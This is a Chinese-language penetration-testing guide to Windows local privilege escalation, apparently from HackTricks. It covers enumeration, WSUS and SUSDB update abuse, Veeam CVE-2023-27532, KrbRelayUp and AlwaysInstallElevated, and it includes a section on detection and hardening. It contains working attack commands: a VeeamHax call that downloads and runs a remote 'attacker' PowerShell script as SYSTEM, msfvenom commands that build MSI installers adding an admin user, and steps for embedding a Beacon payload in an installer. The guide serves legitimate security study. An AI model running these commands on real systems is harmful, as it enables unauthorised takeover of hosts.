# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Windows 本地权限提升

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**查找 Windows 本地权限提升途径的最佳工具：** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

本页面汇总了几篇基础指南中的 Windows 通用权限提升方法。<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> 其实用的枚举流程也参考了社区研讨会和检查清单。<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> 历史攻击内容包括 DerbyCon 上关于 Windows 权限提升的演讲。<sup>[[5]](#references)</sup>

如需快速回顾，请使用[本地权限提升检查清单](../checklist-windows-privilege-escalation.md)。

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Windows 基础理论

### <span class="translation-source-anchor" id="access-tokens"></span>访问令牌

**如果你不了解 Windows 访问令牌，请先阅读以下页面：**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL - DACL/SACL/ACE

**有关 ACL（DACL、SACL、ACE）的更多信息，请参阅以下页面：**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>完整性级别

**如果你不了解 Windows 中的完整性级别，请先阅读以下页面：**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows 安全控制

Windows 中有多种因素可能会**阻止你枚举系统**、运行可执行文件，甚至**检测你的活动**。开始枚举以提升权限之前，你应该先**阅读**以下**页面**，并**枚举**所有这些**防御** **机制**：


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

物理访问也可以将离线 UEFI NVRAM 编辑转化为预启动 DMA，并进一步形成 Windows `SYSTEM` 内存补丁攻击链：

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>管理员保护 / UIAccess 静默提权

通过 `RAiLaunchAdminProcess` 启动的 UIAccess 进程，可在绕过 AppInfo 安全路径检查后被滥用，在不触发提示的情况下获得 High IL。请在此查看专门的 UIAccess/管理员保护绕过流程：

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

可滥用安全桌面辅助功能注册表传播机制，实现任意 SYSTEM 注册表写入（RegPwn）：<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

近期 Windows 版本还引入了一种**SMB 任意端口**本地权限提升路径：特权本地 NTLM 身份验证会通过复用的 SMB TCP 连接进行反射：

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>系统信息

如需在现有 PowerShell 会话中进行本地清点，请参阅[使用 .NET 枚举 Windows](../basic-powershell-for-pentesters/dotnet-enumeration.md)。这些示例可补充以下检查，无需启动单独的枚举可执行文件。

### <span class="translation-source-anchor" id="version-info-enumeration"></span>版本信息枚举

检查 Windows 版本是否存在已知漏洞（同时检查已安装的补丁）。

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>版本漏洞利用

这个[网站](https://msrc.microsoft.com/update-guide/vulnerability)便于搜索 Microsoft 安全漏洞的详细信息。该数据库收录了 4,700 多个安全漏洞，体现了 Windows 环境所呈现的**庞大攻击面**。

**在系统上**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _（Winpeas 内嵌了 watson）_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — 用于盘点操作系统版本、已安装的更新以及可能适用的公告；在认定结果适用之前，请核实具体产品及后续取代该更新的更新。

对于特定版本的本地漏洞利用，请检查**正在运行的进程架构**以及操作系统架构。在 64 位 Windows 上，32 位进程会受到[WOW64 文件系统重定向](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector)的影响：`%windir%\System32`通常会解析为 32 位系统目录， 而 `%windir%\Sysnative` 可让该进程访问原生系统目录。64 位进程无法使用此别名。操作系统版本或缺失 KB 更新的候选结果并不能证明漏洞可利用；请将当前运行的版本、已安装或后续取代该更新的更新、进程架构， 以及漏洞利用前提条件与针对具体问题的 [Microsoft 安全公告](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032)进行比较。

有关服务内存损坏的示例，请参见[由客户端控制的 MIDI 共享内存环形缓冲区偏移量](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions)。已发布的栈偏移量仅适用于经过测试的版本；获得 `LOCAL SERVICE` 权限与随后通过 [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) 提升至 `SYSTEM` 是两个不同的步骤。<sup>[[44]](#references)</sup>

**在本地结合系统信息**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**GitHub 漏洞利用仓库：**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>环境

环境变量中是否保存了任何凭据或 Juicy 信息？

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell 历史记录

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

可写的 [PowerShell 配置文件](../basic-powershell-for-pentesters/#powershell-profile-startup-injection)是另一条启动执行线索；在将其视为权限提升途径之前，请确认权限更高的用户是否确实会加载该配置文件。

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell 转录文件

你可以在 [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/) 中了解如何启用此功能

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` 仅为示例。[PowerShell 转录策略](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription)通常会将文件写入每位用户的“文档”文件夹， 但 `OutputDirectory` 设置或 `Start-Transcript -OutputDirectory` 可以将文件重定向到共享或隐藏文件夹。查看转录文件之前，请检查实际输出路径和文件 ACL：其中可能包含命令参数及输出，包括凭据。只有当可读的转录文件内容泄露了可用的高权限身份，且该身份能够在相关上下文中登录时，它才是一个线索。

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell 模块日志记录

PowerShell 管道执行的详细信息会被记录，包括已执行的命令、命令调用以及脚本的部分内容。不过，可能无法捕获完整的执行详情和输出结果。

要启用此功能，请按照文档中“转录文件”部分的说明操作，并选择 **“模块日志记录”**，而不是 **“PowerShell 转录”**。

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

要查看 PowerShell 日志中的最近 15 条事件，可以运行：

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **脚本块日志记录**

系统会捕获脚本执行的完整活动记录和全部内容，确保代码的每个代码块在运行时都有记录。此过程会保留每项活动的完整审计轨迹，有助于取证和分析恶意行为。通过记录执行时的所有活动，可以深入了解整个过程。

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

脚本块日志事件可在 Windows 事件查看器中的以下路径找到：**应用程序和服务日志 > Microsoft > Windows > PowerShell > Operational**。\
要查看最近 20 条事件，可以使用：

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Internet 设置

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>驱动器

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

先前的指导将风险概括如下：

如果更新请求使用的是 http 而不是 http**S**，则系统可能会遭到入侵。

HTTP WSUS 终结点是值得审查的线索，可能涉及更新元数据拦截。是否能利用还取决于客户端是否使用该 WSUS 服务器、攻击者能否拦截或控制其流量，以及客户端的更新信任和安装策略。仅凭 URL 无法证明能够执行代码。[Microsoft 建议对 WSUS 元数据使用 TLS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus)。

首先，在 cmd 中运行以下命令，检查网络是否使用非 SSL 的 WSUS 更新：

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

或者在 PowerShell 中运行以下命令：

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

如果收到类似以下内容的回复：

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

并且 `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` 或 `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` 等于 `1`。

原先的适用性说明是：

那么，**它就可以被利用。** 如果最后一个注册表项等于 0，则会忽略 WSUS 条目。

当 `UseWUServer` 为 `1` 时，Windows Update 会使用已配置的内网服务。这确认了 HTTP 拦截路径的一项前提，但并不能证明拦截、接受恶意更新或提升权限安装是可行的。当它为 `0` 时，该策略不会选择这个特定的已配置 WSUS 终结点。

要利用这些漏洞，可以使用以下工具：[Wsuxploit](https://github.com/pimps/wsuxploit)、[pyWSUS ](https://github.com/GoSecure/pywsus)——这些是用于在非 SSL 的 WSUS 流量中注入“伪造”更新的中间人武器化利用脚本。

在此阅读相关研究：

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**在此阅读完整报告**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)。<sup>[[33]](#references)</sup>\
基本上，这就是该漏洞利用的缺陷：

> 如果我们有权修改本地用户代理设置，而 Windows 更新使用的是 Internet Explorer 设置中配置的代理，那么我们就可以在本地运行 [PyWSUS](https://github.com/GoSecure/pywsus)，拦截自己的流量，并在我们的资产上以提升后的用户权限运行代码。
>
> 此外，由于 WSUS 服务使用当前用户的设置，因此也会使用该用户的证书存储区。如果我们为 WSUS 主机名生成自签名证书，并将其添加到当前用户的证书存储区，就能够拦截 HTTP 和 HTTPS WSUS 流量。WSUS 不使用类似 HSTS 的机制来实现首次使用时信任类型的证书验证。如果用户信任所提供的证书，且证书具有正确的主机名，服务就会接受该证书。

你可以使用工具 [**WSUSpicious**](https://github.com/GoSecure/wsuspicious)（解禁后）利用此漏洞。

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>由 WSUS 管理员控制的更新

如果当前身份有权在 WSUS 服务器上**发布和批准**更新，则存在另一条途径。检查服务器 `WSUS Administrators` 组的有效成员资格，以及任何委派的 WSUS 权限，然后确定会接收已批准更新的客户端计算机组。[Microsoft 要求具备 WSUS 管理员权限才能批准更新](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate)， 并且[说明了发布信任关系](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29)：客户端必须信任用于本地发布内容的签名证书。在将其视为权限提升途径之前，请确认候选更新已签名且被接受、适用于目标，并且是在权限更高的上下文中安装的。仅凭 HTTP `WUServer` 值或组名，无法证明这些条件成立。

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>滥用 SUSDB 自定义更新：通过 `.txt`/`.esd` 传递未签名载荷

这与拦截 HTTP WSUS 连接所导致的信任边界失效不同：其前提是拥有足够权限访问 **WSUS 数据库 (`SUSDB`) 存储过程**，以发布和批准自定义更新。一种实际可行的切入途径，是将上游 WSUS 计算机帐户中继到托管 `SUSDB` 的独立 MSSQL 服务器；具体前提取决于部署情况， 因此应先枚举 `EXECUTE` 权限，而不是假定拥有 SQL 管理员权限。<sup>[[38]](#references)[[39]](#references)</sup>

对于另一条攻击路径，即将 WSUS 客户端身份验证从 HTTP/8530 中继到 LDAP、SMB 或 AD CS， 请参阅[滥用 WSUS HTTP 进行 NTLM 中继](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8)。

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>确认外部数据库中继和过程权限

在 WSUS 使用外部 SQL Server 的部署中，首先检查 WSUS 服务器帐户是否能够向数据库进行身份验证，以及 NTLM 中继是否能够到达该侦听器。即使直接写入表被拒绝，服务器的 SQL 角色仍可能开放用于发布更新的过程；针对 `SUSDB` 执行 `UPDATE` 失败，并不能证明发布功能已被阻止。在尝试自定义更新之前，请在授权的 SQL 会话中检查有效身份、角色成员资格和过程权限。<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

实时过程定义和已安装的 `SoftwareDistributionPackage.xsd` 有助于重建有效的更新元数据。捆绑包父项和有效负载子项都需要 `UpdateIdentity`（片段类型 `1`）、`LocalizedProperties`（`4`）和 `ExtendedProperties`（`2`）；记录每次 `spImportUpdate` 调用返回的本地修订 ID，并确保捆绑关系、摘要、大小、内容 URL 和修订版本保持一致。这是一个有状态的发布工作流，因此，单次存储过程调用成功并不能证明客户端已执行。<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>构建、定位并批准更新

自定义更新工作流使用合法的 WSUS 过程作为受限发布 API。重要的状态转换如下：<sup>[[38]](#references)</sup>

| 阶段 | 相关存储过程 |
| --- | --- |
| 导入更新元数据 | `spImportUpdate` |
| 存储先决条件、本地化和扩展 XML 片段 | `spSaveXMLFragment` |
| 将内容摘要与攻击者控制的 URL 关联 | `spSetBatchURL` |
| 枚举/创建计算机组并添加客户端 | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| 批准该组安装更新 | 使用 `spDeployUpdate`，并设置 `@actionID = 0` 和 `@isAssigned = 1` |

文件名、摘要、大小和 `CommandLineInstallation` 处理程序必须在导入的元数据/片段中保持一致。分配内容 URL 和目标组后，最终批准操作类似于以下示例；请使用新的更新、组和部署标识符，不要重复使用示例 GUID。<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>扩展驱动的签名绕过

WSUS 通常会拒绝任意未签名的可执行内容。然而，在 `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` 中，.NET `VerifyFile` 路径会在所提供的文件名以 `.txt` 或 `.esd` 结尾时，将其证书检查标志设为 false；随后便会跳过 `CheckCertificateSignature`，而不会先验证这些字节确实是文本或合法的 ESD 映像。因此，未作任何修改、但名称例如为 `payload.exe.txt` 的 PE 文件，可以通过内容验证，之后再由更新的命令行安装处理程序启动。这是策略/类型混淆漏洞，而非签名伪造。<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>兼容 BITS 的暂存与自动化

调用 `spDeployUpdate` 会让 WSUS 获取已注册的内容。源站必须满足 BITS 的 HTTP 要求：仅有可访问的 URL 并不足够，因为传输会先执行 `HEAD`/`GET` 请求，然后发起字节范围请求。不支持 Range 的服务器会导致 WSUS 同步产生 `EventId=364` 事件，指出 BITS 需要 Range 协议标头。<sup>[[39]](#references)</sup>

研究用 PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) 会生成导入/片段/URL/组/部署链所需的 SQL，其中包含用于执行这些语句的修改版 MSSQL 客户端，并提供用于暂存内容的 `BitsWebServer.py`。最简化的授权实验室调用方式如下：<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>无人值守执行与重试持久化

客户端交互取决于策略。`Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`，选项 `4 - Auto download and schedule install`， 会按配置的计划下载并安装已批准的更新，无需用户手动选择。测试中，更新仍处于失败/未完成状态的载荷在回调进程退出后立即再次出现，因此重试行为可能形成反复执行的持久化；这种方式容易引起注意，因为客户端会显示更新失败状态。<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>检测与加固切入点

针对这条攻击链，可从以下服务器端和客户端切入：<sup>[[39]](#references)</sup>

- 审计 `SUSDB` 中对 `spCreateTargetGroup`、`spSetBatchURL` 和 `spDeployUpdate` 的执行情况；调查新建的目标组、外部内容源、`.txt`/`.esd` 更新载荷，以及由非预期主体（尤其是非计算机账户）执行的部署。
- 检查 `C:\Program Files\Update Services\LogFiles`，查找 `ContentSyncAgent`、`FileVerified`、拼写错误的 `FileVerficationFailed` 和 `EventId=364`；关联验证记录与载荷扩展名及内容魔数，而不要仅信任文件后缀。
- 搜寻 Windows Update 安装反复失败/重试的情况，以及名称带有 `.txt` 或 `.esd` 的内容所引发的 PE 执行或异常子进程/网络活动。
- 在数据库服务支持的情况下，启用身份验证扩展保护，并将数据库网络访问限制为 WSUS 服务器和获授权的管理系统。尽量减少并审计自定义更新过程上的 `EXECUTE` 权限。

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>第三方自动更新程序与代理 IPC（本地提权）

许多企业代理都暴露 localhost IPC 接口和特权更新通道。如果可以诱使注册流程连接到攻击者的服务器，而更新程序又信任恶意根 CA 或采用薄弱的签名者检查，本地用户就能投递恶意 MSI，并由 SYSTEM 服务安装。在此查看一种通用技术（基于 Netskope stAgentSvc 链——CVE-2025-0309）：


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532（通过 TCP 9401 获取 SYSTEM 权限）

原始的特定版本说明和侦察备注如下：

Veeam B&R < `11.0.1.1261` 会在本地主机上公开一个 **TCP/9401** 服务，该服务会处理攻击者控制的消息，从而允许以 **NT AUTHORITY\SYSTEM** 身份执行任意命令。<sup>[[12]](#references)</sup>

- **侦察**：确认监听端口和版本，例如运行 `netstat -ano | findstr 9401`，并检查 `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`。

Veeam Backup & Replication 和 Cloud Connect 默认会在 **TCP/9401** 上使用核心备份服务。[Veeam 的公告](https://www.veeam.com/kb4424)称，在备份网络边界内，可未经身份验证泄露加密的配置数据库凭据；另有公开的 PoC 展示了以 **NT AUTHORITY\SYSTEM** 身份执行命令的路径。<sup>[[12]](#references)</sup>该服务可能会绑定到 localhost 以外的地址，因此请检查其实际地址和 PID。

- **侦察**：确认 TCP/9401 属于 `Veeam.Backup.Service.exe`，然后检查已安装的产品及补丁元数据。`netstat -ano | findstr 9401` 和 `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`仅供参考，不能代替完整的补丁检查。
- **已修复版本下限**：Veeam 将 **11a build 11.0.1.1261 P20230227** 和 **12 build 12.0.0.1420 P20230223** 列为首个已修复版本；更早版本均受影响。仅凭四段式文件版本号，无法区分未打补丁的基础版本与在相同版本号基础上应用了后续补丁的版本。在认定边界版本已修复之前，请对照[供应商的版本构建历史](https://www.veeam.com/kb2680)核实补丁标识符。
- **利用**：将 `VeeamHax.exe` 等 PoC 与所需的 Veeam DLL 放在同一目录中，然后通过本地套接字触发 SYSTEM 载荷：

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

该服务会以 SYSTEM 身份执行命令。

所引 PoC 表明，在满足其他前置条件时可以以 SYSTEM 身份执行命令；供应商公告则介绍了凭据泄露问题。

## KrbRelayUp

原始的默认环境说明如下：

在特定条件下，Windows **域**环境中存在一种**本地权限提升**漏洞。这些条件包括：环境未强制执行 **LDAP 签名，** 用户拥有允许其配置 **基于资源的约束委派 (RBCD)** 的自身权限，以及用户能够在域中创建计算机。需要注意的是，使用**默认设置**即可满足这些**要求**。

当合适的 COM 服务器进行身份验证，且被中继的主体对目标对象拥有权限时，本地 Kerberos 中继可以从较低权限的登录会话跨越到高权限目录写入。[KrbRelay 文档](https://github.com/cube0x0/KrbRelay)介绍了 RBCD 和 `msDS-KeyCredentialLink`（影子凭据）LDAP 写入；KrbRelayUp 可自动化其中一些路径。RBCD 链需要适用的委派设置和目标对象权限，而影子凭据链需要密钥凭据写入权限，以及支持证书身份验证路径的 KDC。仅加入域并不意味着这两种路径都可行。

检查实际域控制器的 [LDAP 签名](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing)和 [LDAPS 通道绑定](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)策略， 被中继身份的对象 ACL，以及所选 COM 类的身份验证和模拟级别。调用方的登录类型和凭据上下文很重要：WinRM 会话的行为可能不同于交互式登录或使用新凭据登录。防火墙/OXID 路由和已安装的更新也可能改变结果。将宽松的策略或匹配的 ACL 视为需要审查的对象；被动枚举不应触发 COM 强制、身份验证中继或目录写入。机器帐户影子凭据可能会获取机器票证；但只有该帐户拥有所需的目录复制权限时，才可能进一步走单独的 DCSync 路径。

查找 **漏洞利用，位于** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

有关攻击流程的更多信息，请查看 [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**如果**这两个注册表项都处于**启用**状态（值为 **0x1**），那么任何权限级别的用户都可以**安装** （执行）`*.msi` 文件，并以 NT AUTHORITY\\**SYSTEM** 身份运行。

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit 有效载荷

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

如果你有一个 Meterpreter 会话，可以使用模块 **`exploit/windows/local/always_install_elevated`** 自动执行此技术。

### PowerUP

使用 PowerUp 中的 `Write-UserAddMSI` 命令，在当前目录中创建一个用于提升权限的 Windows MSI 二进制文件。此脚本会生成一个预编译的 MSI 安装程序，提示添加用户/组（因此需要 GUI 访问权限）：

```
Write-UserAddMSI
```

只需执行生成的二进制文件即可提升权限。

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSI 包装器

阅读本教程，了解如何使用此工具创建 MSI 封装程序。请注意，如果你**只是**想要**执行** **命令行**，可以封装一个“**.bat**”文件。


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>使用 WIX 创建 MSI


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>使用 Visual Studio 创建 MSI

- 使用 Cobalt Strike 或 Metasploit **生成**一个**新的 Windows EXE TCP 有效载荷**，保存到 `C:\privesc\beacon.exe`
- 打开 **Visual Studio**，选择 **创建新项目**，然后在搜索框中输入“installer”。选择 **Setup Wizard** 项目并点击 **下一步**。
- 为项目命名，例如 **AlwaysPrivesc**；位置选择 **`C:\privesc`**，勾选**将解决方案和项目放在同一目录中**，然后点击 **创建**。
- 持续点击**下一步**，直到进入第 3 步（选择要包含的文件）。点击 **添加**，选择刚生成的 Beacon 有效载荷，然后点击 **完成**。
- 在 **解决方案资源管理器**中选中 **AlwaysPrivesc** 项目，然后在**属性**中， 将 **TargetPlatform** 从 **x86** 改为 **x64**。
  - 还有其他可更改的属性，例如**作者**和**制造商**，这些属性可以让安装的应用看起来更可信。
- 右键单击项目，然后选择**视图 > 自定义操作**。
- 右键单击**安装**，然后选择**添加自定义操作**。
- 双击**应用程序文件夹**，选择你的**beacon.exe**文件，然后点击**确定**。这样可确保运行安装程序后立即执行 beacon 载荷。
- 在**自定义操作属性**下，将**Run64Bit**更改为**True**。
- 最后，**构建**它。
  - 如果显示警告`File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`，请确保将平台设置为 x64。

### <span class="translation-source-anchor" id="msi-installation"></span>MSI 安装

要在**后台**执行恶意`.msi`文件的**安装**：

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

要利用此漏洞，可以使用：_exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>防病毒软件和检测工具

### <span class="translation-source-anchor" id="audit-settings"></span>审核设置

这些设置决定了要**记录**哪些内容，因此应予以关注

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows 事件转发，了解日志发送到哪里很有用

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

